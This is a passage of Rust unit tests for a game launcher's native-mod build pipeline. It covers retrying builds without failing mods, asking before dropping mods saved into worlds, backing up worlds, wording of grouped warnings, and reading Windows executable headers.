        // (b) An update: a newer release arrives, and a rebuild with `update` moves to it. The
        // build made before it still plays, on the base it was made from, which stays installed.
        install_release(new);
        assert_eq!(
            base_for(Some(native), &backend::installed(), true).as_deref(),
            Some(new)
        );
        assert_eq!(
            update_for(native, &backend::installed()).as_deref(),
            Some(new)
        );
        backend::need_prepared(native).unwrap();
        // Windows counts a version as running while another program holds one of its executables
        // for itself. Something did so for a moment right after the install, once on CI, so wait
        // that out: the refusal checked here is the native build's.
        let mut refused = backend::remove_version(old).unwrap_err();
        for _ in 0..50 {
            if refused.contains(native) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(200));
            refused = backend::remove_version(old).unwrap_err();
        }
        assert!(refused.contains(native), "{refused}");
        // (c) Switching the selected version leaves the build and its base as they are.
        let mut settings = backend::Settings::load();
        settings.selected = Some(new.into());
        settings.save().unwrap();
        backend::need_prepared(native).unwrap();
        assert_eq!(backend::resources(native), backend::resources(old));
    }

    #[test]
    fn isolation_keeps_cancellation_exact_after_a_retry() {
        let _guard = scratch_state();
        let mut attempts = 0;
        let result = isolated(
            |skip| {
                attempts += 1;
                if skip.is_empty() {
                    return Err(Failed::Mods {
                        left: vec![LeftOut {
                            id: "broken".into(),
                            version: "1.0.0".into(),
                            why: isolate::Why::OtherVersion,
                        }],
                        error: "compiler failure".into(),
                        compiling: true,
                        grouped: false,
                    });
                }
                assert_eq!(skip[0].id, "broken");
                Err(Failed::Other(CANCELLED.into()))
            },
            &|_| {},
        );
        assert_eq!(String::from(result.unwrap_err()), CANCELLED);
        assert_eq!(attempts, 2);
    }

    /// #18469: a folder with no mods says so instead of failing with an empty message; once
    /// mods were left out, the error keeps naming them and the diagnostic that left them out.
    #[test]
    fn isolation_says_why_nothing_was_built() {
        let _guard = scratch_state();
        let result = isolated(|_| Err(Failed::Nothing), &|_| {});
        assert!(matches!(result, Err(Failed::Nothing)), "{result:?}");
        let result = isolated(
            |skip| {
                if !skip.is_empty() {
                    return Err(Failed::Nothing);
                }
                Err(Failed::Mods {
                    left: vec![LeftOut {
                        id: "broken".into(),
                        version: "1.0.0".into(),
                        why: isolate::Why::OtherVersion,
                    }],
                    error: "compiler failure".into(),
                    compiling: true,
                    grouped: false,
                })
            },
            &|_| {},
        );
        let error = String::from(result.unwrap_err());
        assert!(error.contains("broken"), "{error}");
        assert!(error.ends_with("compiler failure"), "{error}");
    }

    /// A build of the mod `left` on the stock game `base`, kept from earlier, that left it out: the
    /// folder with the mod and the build's version.
    fn kept_build(base: &str, left: &LeftOut) -> (PathBuf, String) {
        let resources = backend::resources(base);
        fs::create_dir_all(&resources).unwrap();
        fs::write(resources.join("horizon-resources.json"), "{}").unwrap();
        write_registry_report(&resources);
        let game = backend::version_dir(base);
        fs::write(game.join(".installed"), "").unwrap();
        fs::write(
            game.join("developer.json"),
            serde_json::json!({"revision": A}).to_string(),
        )
        .unwrap();
        if cfg!(windows) {
            fs::copy(std::env::current_exe().unwrap(), game.join(backend::CLIENT)).unwrap();
        }
        let folder = dir(&format!("{base}-mods"));
        write_native(&folder.join("earshot"), "earshot", A, MIXINS_REV);
        fs::write(
            folder.join("earshot/Cargo.toml"),
            "[package]\nname='earshot'\nversion='0.3.0'\n[dependencies]\nhorizon-mod-api={path='.horizon/sdk/api/crates/horizon-mod-api'}\n",
        )
        .unwrap();
        let input = bundle_in(&folder.join("earshot")).unwrap().unwrap();
        let platform = platform_for_game(base).unwrap();
        let key = format!("{}:{base}", platform.cache_key().unwrap_or_default());
        let version = version_for(
            A,
            MIXINS_REV,
            Profile::Optimized,
            Target::Client,
            Some(&key),
            None,
            std::slice::from_ref(&input),
        )
        .unwrap();
        let out = backend::version_dir(&version);
        fs::create_dir_all(&out).unwrap();
        fs::write(out.join(".installed"), "").unwrap();
        fs::write(out.join(backend::CLIENT), "stock game").unwrap();
        fs::write(
            out.join("native-mods.json"),
            serde_json::json!({
                "base": base,
                "horizon": A,
                "target": "client",
                "left_out": [left.to_json()],
            })
            .to_string(),
        )
        .unwrap();
        (folder, version)
    }

    /// Saves a world `name` with the mod `id` into the game folder `home`.
    pub(crate) fn save_world(home: &Path, name: &str, id: &str) {
        let world = home.join("saves").join(name);
        fs::create_dir_all(&world).unwrap();
        let record = Tag::compound([
            ("ModId", Tag::String(id.into())),
            ("ModVersion", Tag::String("1.0.0".into())),
        ]);
        let level = Tag::compound([
            (
                "Data",
                Tag::compound([("LevelName", Tag::String(name.into()))]),
            ),
            (
                "fml",
                Tag::compound([("LoadingModList", Tag::List(vec![record]))]),
            ),
        ]);
        let bytes = nbt::write_named(
            &nbt::NamedTag {
                name: "".into(),
                tag: level,
            },
            Limits::default(),
        )
        .unwrap();
        fs::write(world.join("level.dat"), bytes).unwrap();
    }

    #[test]
    fn only_a_trial_dropped_after_a_failed_start_asks_about_its_worlds() {
        if !in_own_home(
            "native_mods::tests::only_a_trial_dropped_after_a_failed_start_asks_about_its_worlds",
        ) {
            return;
        }
        let _guard = scratch_state();
        let _offline = Operation::with(Err("offline".into()));
        backend::Settings::load().allow_native_mods().unwrap();
        trust_native_code();
        let base = "developer-tried";
        let unused = LeftOut {
            id: "earshot".into(),
            version: "0.3.0".into(),
            why: isolate::Why::OtherVersion,
        };
        let (folder, version) = kept_build(base, &unused);
        let instance = instances::selected();
        fs::create_dir_all(instance.home.join(INSTALLED)).unwrap();
        install_hmod(&folder.join("earshot"), &instance.home, "earshot", "");
        crate::browser::java::set_enabled(&instance.home, "earshot", true).unwrap();
        let sha = crate::native_status::digest_of_mod(&instance.home, "earshot").unwrap();
        // The kept build has the mod, as one that was only tried.
        let record = serde_json::json!({
            "base": base, "horizon": A, "target": "client", "rules": RULES,
            "external_source": false, "trial_build": true, "left_out": [],
            "mods": [{"id": "earshot", "version": "0.3.0", "sha256": sha, "trial": true}],
        });
        fs::write(
            backend::version_dir(&version).join("native-mods.json"),
            record.to_string(),
        )
        .unwrap();
        save_world(&instance.home, "Lake", "earshot");
        let build = |instance: &Instance, back_up| {
            trust_native_code();
            build_installed(
                base,
                instance,
                None,
                Asked {
                    caller: Caller::Window,
                    back_up,
                    diagnostics: Diagnostics::default(),
                },
                |_| {},
                |_| false,
            )
        };
        // Nothing is left out: no question, no backup, and the instance plays the build.
        assert_eq!(build(&instance, BackUp::Ask).unwrap(), version);
        let backups = instance.home.join("backups");
        assert!(!backups.exists());
        let played = instances::find_id(&instance.id).unwrap();
        assert_eq!(played.version.as_deref(), Some(&*version));

        // The game refuses the mod at startup: the retry without it asks before it builds or
        // moves the instance.
        let failed = Recovery::read(&played.id, &version, &record, Some("earshot")).unwrap();
        let Err(Failed::Worlds(stake)) = build(&played, failed.retry().1) else {
            panic!("the mod was dropped without asking")
        };
        assert_eq!(stake.mods, ["earshot"]);
        assert_eq!(stake.worlds, ["Lake"]);
        assert!(
            stake.text.contains("built without earshot") && stake.text.contains("“Lake”"),
            "{}",
            stake.text
        );
        assert!(!backups.exists());
        let now = instances::find_id(&played.id).unwrap();
        assert_eq!(now.version, played.version);
        // Agreed: backed up before the build goes on, which here ends for want of the network.
        assert!(!matches!(
            build(&played, stake.agreed),
            Err(Failed::Worlds(_))
        ));
        assert_eq!(fs::read_dir(backups).unwrap().count(), 1);
        fs::remove_dir_all(folder).unwrap();
    }

    /// Another instance's build of the same files must not take the place of one that has the mod.
    #[test]
    fn a_trial_build_without_a_mod_is_another_build() {
        let left = |id: &str, why| LeftOut {
            id: id.into(),
            version: "1".into(),
            why,
        };
        let unfit = |id| left(id, Why::Unfit("changed".into()));
        let all = trial_key("key", &[]);
        let without = trial_key("key", &[unfit("map"), unfit("hud")]);
        assert_ne!(all, without);
        assert_ne!(without, trial_key("key", &[unfit("map")]));
        assert_eq!(without, trial_key("key", &[unfit("hud"), unfit("map")]));
        // Found again without compiling it once more.
        let failed = left("map", Why::DidNotBuild(None));
        assert_eq!(all, trial_key("key", &[failed]));
    }

    #[test]
    fn agreeing_covers_only_the_mods_and_worlds_shown() {
        let _guard = scratch_state();
        let home = dir("agreed-worlds");
        save_world(&home, "First", "earshot");
        save_world(&home, "Second", "greeter");
        let ask = |id: &str, back_up: &BackUp| {
            let left = LeftOut {
                id: id.into(),
                version: "1.0.0".into(),
                why: isolate::Why::DidNotBuild(Some("It broke.".into())),
            };
            match guard_worlds(&home, &[left], &[], "this game", back_up, &|_| {}) {
                Ok(()) => None,
                Err(Failed::Worlds(stake)) => Some(*stake),
                Err(other) => panic!("{other:?}"),
            }
        };
        let backups = || fs::read_dir(home.join("backups")).map_or(0, Iterator::count);
        let first = ask("earshot", &BackUp::Ask).unwrap();
        assert_eq!(
            (&first.worlds[..], backups()),
            (&["First".to_owned()][..], 0)
        );
        assert!(ask("earshot", &first.agreed).is_none());
        assert_eq!(backups(), 1);
        // Another mod, in another world: a new question, and nothing backed up for it.
        let second = ask("greeter", &first.agreed).unwrap();
        assert_eq!(
            (&second.worlds[..], backups()),
            (&["Second".to_owned()][..], 1)
        );
        // The build then starts over: the first answer still counts.
        assert!(
            ask("earshot", &second.agreed).is_none() && ask("greeter", &second.agreed).is_none()
        );
        // The same mod in a world that wasn't shown.
        save_world(&home, "Third", "earshot");
        assert!(ask("earshot", &second.agreed).is_some());
        fs::remove_dir_all(home).unwrap();
    }

    #[test]
    fn a_kept_build_asks_about_the_worlds_of_every_instance() {
        if !in_own_home("native_mods::tests::a_kept_build_asks_about_the_worlds_of_every_instance")
        {
            return;
        }
        let _guard = scratch_state();
        let _offline = Operation::with(Err("offline".into()));
        let failed = LeftOut {
            id: "earshot".into(),
            version: "0.3.0".into(),
            why: isolate::Why::DidNotBuild(Some("It broke.".into())),
        };
        backend::Settings::load().allow_native_mods().unwrap();
        let base = "developer-kept-worlds";
        let (folder, version) = kept_build(base, &failed);
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        // Neither an explicit source folder nor a server export inherits
        // the installation-wide switch, even with these exact files cached.
        for target in [Target::Client, Target::Server] {
            let options = BuildOptions {
                external_source: target == Target::Client,
                ..BuildOptions::default()
            };
            assert!(matches!(
                pipeline(&lease, base, &folder, Profile::Optimized, target, options, &|_| {}),
                Err(Failed::Unconsented(ids)) if ids == ["earshot"]
            ));
        }
        let build = |home: &Path, back_up: BackUp| {
            let options = BuildOptions {
                worlds: Some(home),
                back_up,
                ..BuildOptions::default()
            };
            let (profile, target) = (Profile::Optimized, Target::Client);
            trust_native_code();
            pipeline(&lease, base, &folder, profile, target, options, &|_| {})
        };
        // The instance that made it has no world with the mod.
        let first = dir("kept-worlds-first");
        assert_eq!(build(&first, BackUp::Ask).unwrap().version, version);
        let second = dir("kept-worlds-second");
        save_world(&second, "Home", "earshot");
        let Err(Failed::Worlds(stake)) = build(&second, BackUp::Ask) else {
            panic!("the other instance's world must be asked about");
        };
        assert_eq!(
            (&stake.worlds[..], &stake.mods[..]),
            (&["Home".to_owned()][..], &["earshot".to_owned()][..])
        );
        // An update backs them up itself, once the build is there.
        let later = BackUp::Later(Box::new(stake.agreed.clone()));
        assert_eq!(build(&second, later).unwrap().version, version);
        assert!(!second.join("backups").exists());
        let built = build(&second, stake.agreed).unwrap();
        assert_eq!((built.version, built.left_out), (version, vec![failed]));
        assert_eq!(fs::read_dir(second.join("backups")).unwrap().count(), 1);
        for used in [folder, first, second] {
            fs::remove_dir_all(used).unwrap();
        }
    }

    /// It is left out like any other, so the build goes on without it, and a world saved with it is
    /// asked about first.
    #[test]
    fn a_mod_whose_cargo_toml_is_refused_does_not_stop_the_others() {
        if !in_own_home(
            "native_mods::tests::a_mod_whose_cargo_toml_is_refused_does_not_stop_the_others",
        ) {
            return;
        }
        backend::Settings::load().allow_native_mods().unwrap();
        let _guard = scratch_state();
        let _offline = Operation::with(Err("offline".into()));
        let base = "developer-refused-project";
        let failed = LeftOut {
            id: "earshot".into(),
            version: "0.3.0".into(),
            why: isolate::Why::DidNotBuild(None),
        };
        let (folder, _) = kept_build(base, &failed);
        fs::write(folder.join("earshot/Cargo.toml"), "[dependencies]\n").unwrap();
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let home = dir("refused-project-home");
        let build = |target| {
            let options = BuildOptions {
                worlds: Some(&home),
                ..BuildOptions::default()
            };
            let profile = Profile::Optimized;
            trust_native_code();
            pipeline(&lease, base, &folder, profile, target, options, &|_| {})
        };
        let Err(Failed::Mods {
            left, compiling, ..
        }) = build(Target::Client)
        else {
            panic!("the mod must be left out");
        };
        assert_eq!((left.len(), &*left[0].id, compiling), (1, "earshot", false));
        assert!(left[0].label().contains("no package name"));
        // A server export leaves nothing out.
        assert!(matches!(build(Target::Server), Err(Failed::Other(_))));
        save_world(&home, "Home", "earshot");
        assert!(matches!(build(Target::Client), Err(Failed::Worlds(_))));
        for used in [folder, home] {
            fs::remove_dir_all(used).unwrap();
        }
    }

    /// #24310: when every native mod doesn't fit and the player builds
    /// without them, the retry builds the stock game with them left out
    /// instead of dead-ending: `pipeline` no longer answers
    /// `Failed::Nothing` when mods were left out, so `isolated` returns
    /// the build with the left-out mods recorded on it.
    #[test]
    fn building_without_the_unfit_mods_builds_the_stock_game() {
        if !in_own_home("native_mods::tests::building_without_the_unfit_mods_builds_the_stock_game")
        {
            return;
        }
        let _guard = scratch_state();
        let _offline = Operation::with(Err("offline".into()));
        backend::Settings::load().allow_native_mods().unwrap();
        let base = "developer-skip-all";
        let unfit = LeftOut {
            id: "earshot".into(),
            version: "0.3.0".into(),
            why: isolate::Why::Unfit("earshot doesn't fit".into()),
        };
        let (folder, version) = kept_build(base, &unfit);
        let lease = crate::native_cache::Cache::acquire(&backend::build_dir()).unwrap();
        let mut calls = 0;
        let result = isolated(
            |skip| {
                calls += 1;
                if skip.is_empty() {
                    return Err(Failed::Mods {
                        left: vec![unfit.clone()],
                        error: "earshot doesn't fit".into(),
                        compiling: false,
                        grouped: false,
                    });
                }
                trust_native_code();
                pipeline(
                    &lease,
                    base,
                    &folder,
                    Profile::Optimized,
                    Target::Client,
                    BuildOptions {
                        skip,
                        ..BuildOptions::default()
                    },
                    &|_| {},
                )
            },
            &|_| {},
        );
        let built = result.unwrap();
        assert_eq!(built.version, version);
        assert_eq!(built.left_out, [unfit]);
        assert_eq!(calls, 2);
        fs::remove_dir_all(folder).unwrap();
    }

    #[test]
    fn a_mod_saved_into_a_world_is_never_switched_off_without_the_players_choice() {
        use horizon_platform::mod_package::sdk::{INDEX, SCHEMA};
        let _guard = scratch_state();
        let home = dir("guard-worlds");
        save_world(&home, "Home", "greeter");
        let left = |why| LeftOut {
            id: "greeter".into(),
            version: "1.0.0".into(),
            why,
        };
        let build = "nightly-2026-11-20 (9a8b7c6)";
        // A mod that fit but didn't compile goes through the same rule as one that doesn't fit.
        for (why, headline, unbuilt) in [
            (
                isolate::Why::DidNotBuild(Some("It broke.".into())),
                "greeter didn't build on nightly-2026-11-20 (9a8b7c6).",
                vec!["greeter".to_owned()],
            ),
            (
                isolate::Why::Unfit("why".into()),
                "greeter doesn't fit nightly-2026-11-20 (9a8b7c6).",
                vec![],
            ),
        ] {
            let stopped = guard_worlds(&home, &[left(why)], &[], build, &BackUp::Ask, &|_| {});
            let Err(Failed::Worlds(stake)) = stopped else {
                panic!("a world saved with the mod must stop the build");
            };
            assert!(stake.text.starts_with(headline), "{}", stake.text);
            assert_eq!(stake.worlds, ["Home"]);
            assert_eq!(stake.mods, ["greeter"]);
            assert_eq!(stake.unbuilt, unbuilt);
            assert_eq!(stake.backups, home.join("backups"));
            assert!(
                !home.join("backups").exists(),
                "nothing is backed up unasked"
            );
        }
        let pin =
            format!("{:x}", Sha256::digest(home.to_string_lossy().as_bytes()))[..40].to_owned();
        let sdk = root().join("sdk").join(&pin);
        fs::create_dir_all(sdk.parent().unwrap()).unwrap();
        fs::create_dir(&sdk).unwrap();
        fs::write(
            sdk.join(INDEX),
            serde_json::json!({
                "schema": SCHEMA,
                "build": {
                    "commit": pin, "game": "26.3", "date": "2026-11-22",
                    "nightly": "nightly-2026-11-22"
                }
            })
            .to_string(),
        )
        .unwrap();
        let verdict = fit::Verdict::NoList {
            made_for: pin,
            why: None,
            age: fit::Age::Newer,
        };
        let stopped = guard_worlds(
            &home,
            &[left(isolate::Why::Newer(fit::line(
                "greeter", &verdict, build,
            )))],
            &[("greeter".into(), verdict)],
            build,
            &BackUp::Ask,
            &|_| {},
        );
        fs::remove_dir_all(sdk).unwrap();
        let Err(Failed::Worlds(stake)) = stopped else {
            panic!("a world saved with the newer mod must stop the build");
        };
        assert_eq!(stake.worlds, ["Home"]);
        assert!(
            stake.text.contains("Opening it without greeter"),
            "{}",
            stake.text
        );
        assert!(
            stake.text.ends_with(
                "Update this instance to the Nov 22 update to use it: instance settings, Installation, Game version."
            ),
            "{}",
            stake.text
        );

        // A mod that failed to compile but is in no world isn't part of the stop.
        let Err(Failed::Worlds(stake)) = guard_worlds(
            &home,
            &[left(isolate::Why::DidNotBuild(Some("It broke.".into()))), {
                let mut other = left(isolate::Why::DidNotBuild(Some("It broke.".into())));
                other.id = "elsewhere".into();
                other
            }],
            &[],
            build,
            &BackUp::Ask,
            &|_| {},
        ) else {
            panic!("a world saved with the mod must stop the build");
        };
        assert_eq!(stake.mods, ["greeter"]);
        assert_eq!(stake.unbuilt, ["greeter"]);
        // Chosen: the world is backed up first, then the build may go on without the mod.
        let said = std::cell::RefCell::new(Vec::new());
        guard_worlds(
            &home,
            &[left(isolate::Why::DidNotBuild(Some("It broke.".into())))],
            &[],
            build,
            &BackUp::All,
            &|step| said.borrow_mut().push(step),
        )
        .unwrap();
        assert_eq!(fs::read_dir(home.join("backups")).unwrap().count(), 1);
        assert!(matches!(said.borrow().as_slice(), [Step::BackedUp(_)]));
        // A mod no world was saved with is switched off with no question.
        let other = LeftOut {
            id: "other".into(),
            version: "1.0.0".into(),
            why: isolate::Why::DidNotBuild(Some("It broke.".into())),
        };
        assert!(guard_worlds(&home, &[other], &[], build, &BackUp::Ask, &|_| {}).is_ok());
        fs::remove_dir_all(home).unwrap();
    }

    /// #24312: several plainly-unfit mods saved into one world warn once for
    /// that world instead of repeating the full paragraph per mod.
    #[test]
    fn several_unfit_mods_in_one_world_warn_once_per_world() {
        let _guard = scratch_state();
        let home = dir("guard-worlds-grouped");
        let world = home.join("saves").join("Home");
        fs::create_dir_all(&world).unwrap();
        let record = |id: &str| {
            Tag::compound([
                ("ModId", Tag::String(id.into())),
                ("ModVersion", Tag::String("1.0.0".into())),
            ])
        };
        let level = Tag::compound([
            (
                "Data",
                Tag::compound([("LevelName", Tag::String("Home".into()))]),
            ),
            (
                "fml",
                Tag::compound([(
                    "LoadingModList",
                    Tag::List(vec![record("greeter"), record("other")]),
                )]),
            ),
        ]);
        let bytes = nbt::write_named(
            &nbt::NamedTag {
                name: "".into(),
                tag: level,
            },
            Limits::default(),
        )
        .unwrap();
        fs::write(world.join("level.dat"), bytes).unwrap();
        // A second world holding only greeter: its warning must survive
        // greeter's Home paragraph being grouped with other's.
        let solo = home.join("saves").join("Solo");
        fs::create_dir_all(&solo).unwrap();
        let solo_level = Tag::compound([
            (
                "Data",
                Tag::compound([("LevelName", Tag::String("Solo".into()))]),
            ),
            (
                "fml",
                Tag::compound([("LoadingModList", Tag::List(vec![record("greeter")]))]),
            ),
        ]);
        fs::write(
            solo.join("level.dat"),
            nbt::write_named(
                &nbt::NamedTag {
                    name: "".into(),
                    tag: solo_level,
                },
                Limits::default(),
            )
            .unwrap(),
        )
        .unwrap();
        let left = |id: &str, why| LeftOut {
            id: id.into(),
            version: "1.0.0".into(),
            why,
        };
        let stopped = guard_worlds(
            &home,
            &[
                left("greeter", isolate::Why::Unfit("why".into())),
                left("other", isolate::Why::OtherVersion),
            ],
            &[],
            "nightly-2026-11-20 (9a8b7c6)",
            &BackUp::Ask,
            &|_| {},
        );
        let Err(Failed::Worlds(stake)) = stopped else {
            panic!("a world saved with the mods must stop the build");
        };
        // Directory order differs by platform; both worlds are at stake.
        assert_eq!(stake.worlds.len(), 2);
        assert!(stake.worlds.contains(&"Home".to_string()));
        assert!(stake.worlds.contains(&"Solo".to_string()));
        assert_eq!(stake.mods, ["greeter", "other"]);
        assert!(
            stake.text.contains("greeter and other don't fit"),
            "{}",
            stake.text
        );
        assert_eq!(
            stake.text.matches("Opening it without them").count(),
            1,
            "{}",
            stake.text
        );
        // Greeter's Solo world keeps its own warning even though greeter
        // is covered by Home's grouped paragraph.
        assert!(stake.text.contains("Solo"), "{}", stake.text);
        assert!(
            stake.text.contains("Opening it without greeter"),
            "{}",
            stake.text
        );
        fs::remove_dir_all(home).unwrap();
    }

    /// A grouped world only suppresses plain-unfit mods; Newer and DidNotBuild
    /// mods saved into the same world still keep their per-mod paragraphs.
    #[test]
    fn grouped_world_still_names_newer_and_unbuilt_mods() {
        let _guard = scratch_state();
        let home = dir("guard-worlds-grouped-mixed");
        let world = home.join("saves").join("Home");
        fs::create_dir_all(&world).unwrap();
        let record = |id: &str| {
            Tag::compound([
                ("ModId", Tag::String(id.into())),
                ("ModVersion", Tag::String("1.0.0".into())),
            ])
        };
        let level = Tag::compound([
            (
                "Data",
                Tag::compound([("LevelName", Tag::String("Home".into()))]),
            ),
            (
                "fml",
                Tag::compound([(
                    "LoadingModList",
                    Tag::List(vec![record("a"), record("b"), record("c"), record("d")]),
                )]),
            ),
        ]);
        fs::write(
            world.join("level.dat"),
            nbt::write_named(
                &nbt::NamedTag {
                    name: "".into(),
                    tag: level,
                },
                Limits::default(),
            )
            .unwrap(),
        )
        .unwrap();
        let left = |id: &str, why| LeftOut {
            id: id.into(),
            version: "1.0.0".into(),
            why,
        };
        let stopped = guard_worlds(
            &home,
            &[
                left("a", isolate::Why::Unfit("why".into())),
                left("b", isolate::Why::OtherVersion),
                left("c", isolate::Why::Newer("newer".into())),
                left("d", isolate::Why::DidNotBuild(Some("It broke.".into()))),
            ],
            &[],
            "nightly-2026-11-20 (9a8b7c6)",
            &BackUp::Ask,
            &|_| {},
        );
        let Err(Failed::Worlds(stake)) = stopped else {
            panic!("a world saved with the mods must stop the build");
        };
        assert!(stake.text.contains("a and b don't fit"), "{}", stake.text);
        assert!(
            stake.text.contains("Opening it without c"),
            "{}",
            stake.text
        );
        assert!(
            stake.text.contains("Opening it without d"),
            "{}",
            stake.text
        );
        assert!(
            stake
                .text
                .split("\n\n")
                .any(|p| p.contains("Opening it without c") && p.contains("Home")),
            "{}",
            stake.text
        );
        assert!(
            stake
                .text
                .split("\n\n")
                .any(|p| p.contains("Opening it without d") && p.contains("Home")),
            "{}",
            stake.text
        );
        fs::remove_dir_all(home).unwrap();
    }

    /// Grouping is keyed by world path, not display name: a second folder with
    /// the same LevelName is not suppressed by the grouped world.
    #[test]
    fn grouped_world_does_not_suppress_another_world_with_same_display_name() {
        let _guard = scratch_state();
        let home = dir("guard-worlds-grouped-same-name");
        let record = |id: &str| {
            Tag::compound([
                ("ModId", Tag::String(id.into())),
                ("ModVersion", Tag::String("1.0.0".into())),
            ])
        };
        let write_world = |folder: &str, mods: &[&str]| {
            let dir = home.join("saves").join(folder);
            fs::create_dir_all(&dir).unwrap();
            let level = Tag::compound([
                (
                    "Data",
                    Tag::compound([("LevelName", Tag::String("Home".into()))]),
                ),
                (
                    "fml",
                    Tag::compound([(
                        "LoadingModList",
                        Tag::List(mods.iter().map(|m| record(m)).collect()),
                    )]),
                ),
            ]);
            fs::write(
                dir.join("level.dat"),
                nbt::write_named(
                    &nbt::NamedTag {
                        name: "".into(),
                        tag: level,
                    },
                    Limits::default(),
                )
                .unwrap(),
            )
            .unwrap();
        };
        write_world("A", &["greeter", "other"]);
        write_world("B", &["greeter"]);
        let left = |id: &str, why| LeftOut {
            id: id.into(),
            version: "1.0.0".into(),
            why,
        };
        let stopped = guard_worlds(
            &home,
            &[
                left("greeter", isolate::Why::Unfit("why".into())),
                left("other", isolate::Why::OtherVersion),
            ],
            &[],
            "nightly-2026-11-20 (9a8b7c6)",
            &BackUp::Ask,
            &|_| {},
        );
        let Err(Failed::Worlds(stake)) = stopped else {
            panic!("worlds saved with the mods must stop the build");
        };
        assert!(
            stake.text.contains("greeter and other don't fit"),
            "{}",
            stake.text
        );
        assert!(
            stake.text.contains("Opening it without greeter"),
            "{}",
            stake.text
        );
        fs::remove_dir_all(home).unwrap();
    }

    /// #24312: a grouped refusal is returned as-is when the retry then has
    /// nothing left to build, without per-mod labels repeated above it.
    #[test]
    fn a_grouped_refusal_is_not_prefaced_with_per_mod_labels() {
        let _guard = scratch_state();
        let grouped = "2 mods aren't compatible with the Dec 13 update.\nEarshot and Greeter haven't been updated for this version. Details are in the build log.";
        let result = isolated(
            |skip| {
                if skip.is_empty() {
                    return Err(Failed::Mods {
                        left: vec![LeftOut {
                            id: "earshot".into(),
                            version: "1.0.0".into(),
                            why: isolate::Why::Unfit("why".into()),
                        }],
                        error: grouped.to_string(),
                        compiling: false,
                        grouped: true,
                    });
                }
                Err(Failed::Nothing)
            },
            &|_| {},
        );
        let Failed::Other(text) = result.unwrap_err() else {
            panic!("the grouped refusal passes through alone");
        };
        assert_eq!(text, grouped);
    }

    #[test]
    fn isolation_bounds_recompiles_and_keeps_the_failure() {
        let _guard = scratch_state();
        let mut attempts = 0;
        let result = isolated(
            |skip| {
                attempts += 1;
                assert_eq!(skip.len(), attempts - 1);
                Err(Failed::Mods {
                    left: vec![LeftOut {
                        id: format!("broken_{attempts}"),
                        version: "1.0.0".into(),
                        why: isolate::Why::OtherVersion,
                    }],
                    error: "compiler failure".into(),
                    compiling: true,
                    grouped: false,
                })
            },
            &|_| {},
        );
        let error = String::from(result.unwrap_err());
        assert_eq!(attempts, COMPILE_RETRIES + 1);
        assert!(error.contains("broken_1 was left out"), "{error}");
        assert!(error.ends_with("compiler failure"), "{error}");
    }

    #[test]
    fn pe_machine_reads_the_architecture_after_validating_both_headers() {
        let dir = dir("pe-machine");
        let executable = dir.join("game.exe");
        let mut image = vec![0; 70];
        image[..2].copy_from_slice(b"MZ");
        image[0x3c..0x40].copy_from_slice(&64_u32.to_le_bytes());
        image[64..68].copy_from_slice(b"PE\0\0");
        image[68..70].copy_from_slice(&rust_toolchain::WINDOWS_ARM64_MACHINE.to_le_bytes());
        fs::write(&executable, &image).unwrap();
        assert_eq!(pe_machine(&executable).unwrap(), 0xaa64);

        image[64] = b'X';
        fs::write(&executable, image).unwrap();
        assert!(pe_machine(&executable)
            .unwrap_err()
            .contains("missing PE signature"));
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn windows_build_platform_follows_the_selected_games_pe_machine() {
        let x64 = windows_build_platform(
            rust_toolchain::WINDOWS_X64_MACHINE,
            rust_toolchain::WINDOWS_X64_TARGET,
        )
        .unwrap();
        assert_eq!(x64.target, Some(rust_toolchain::WINDOWS_X64_TARGET));
        assert_eq!(x64.machine, Some(rust_toolchain::WINDOWS_X64_MACHINE));
        assert_eq!(x64.cache_key(), Some("windows-x64-gnu-runtime-v1"));

        let arm64 = windows_build_platform(
            rust_toolchain::WINDOWS_ARM64_MACHINE,
            rust_toolchain::WINDOWS_ARM64_TARGET,
        )
        .unwrap();
        assert_eq!(arm64.target, Some(rust_toolchain::WINDOWS_ARM64_TARGET));
        assert_eq!(arm64.machine, Some(rust_toolchain::WINDOWS_ARM64_MACHINE));
        assert_eq!(
            arm64.cache_key(),
            Some(rust_toolchain::WINDOWS_ARM64_TARGET)
        );

        assert!(windows_build_platform(
            rust_toolchain::WINDOWS_X64_MACHINE,
            rust_toolchain::WINDOWS_ARM64_TARGET,
        )
        .is_err());
        assert!(windows_build_platform(
            rust_toolchain::WINDOWS_ARM64_MACHINE,
            rust_toolchain::WINDOWS_X64_TARGET,
        )
        .is_err());
        assert!(windows_build_platform(0xa641, rust_toolchain::WINDOWS_ARM64_TARGET).is_err());
    }

    #[test]
    fn client_runtime_reuses_base_resources_but_server_exports_remain_standalone() {
        let source = dir("resource-base");
        let client = dir("resource-client");
        let server = dir("resource-server");
        fs::create_dir_all(source.join(".local/horizon-client/26.3")).unwrap();
        fs::write(source.join(".local/horizon-client/26.3/data"), b"prepared").unwrap();
        fs::write(source.join("horizon-ctl"), b"control").unwrap();
        copy_base(&source, &client, Target::Client, true).unwrap();
        copy_base(&source, &server, Target::Server, false).unwrap();
        assert!(!client.join(".local").exists());
        assert_eq!(fs::read(client.join("horizon-ctl")).unwrap(), b"control");
        assert_eq!(
            fs::read(server.join(".local/horizon-client/26.3/data")).unwrap(),
            b"prepared"
        );
        for path in [source, client, server] {
            fs::remove_dir_all(path).unwrap();
        }
    }

    #[test]
    fn a_rebuild_excludes_the_engine_and_unsupported_build_artifacts() {
        use std::ffi::OsStr;
        for own in [
            backend::CLIENT,
            ".installed",
            "native-mods.json",
            "native-data",
        ] {
            assert!(!carried_over(OsStr::new(own), Target::Client), "{own}");
        }
        for kept in ["horizon-ctl", "resources", "LICENSE"] {
            assert!(carried_over(OsStr::new(kept), Target::Client), "{kept}");
        }
        // A server build keeps neither the game's own binary nor a stale `horizon-engine` the
        // base shipped, which would run unmodded beside the built one.
        let engine = Target::Server.binary();
        assert!(
            !carried_over(OsStr::new(&engine), Target::Server),
            "{engine}"
        );
        assert!(!carried_over(OsStr::new(backend::CLIENT), Target::Server));
        assert!(carried_over(OsStr::new("resources"), Target::Server));
    }

    /// Takes the shared test lock after checking that settings, build log and builds resolve
    /// under the lib tests' scratch home, never a real install (no env changes: they race). A
    /// home the developer set with `HORIZON_LAUNCHER_HOME` / `HORIZON_HOME` is theirs to choose.
    pub(super) fn scratch_state() -> std::sync::MutexGuard<'static, ()> {
        let scratch = crate::data_location::test_home();
        let set = |name| std::env::var_os(name).is_some();
        if !set("HORIZON_LAUNCHER_HOME") {
            assert!(
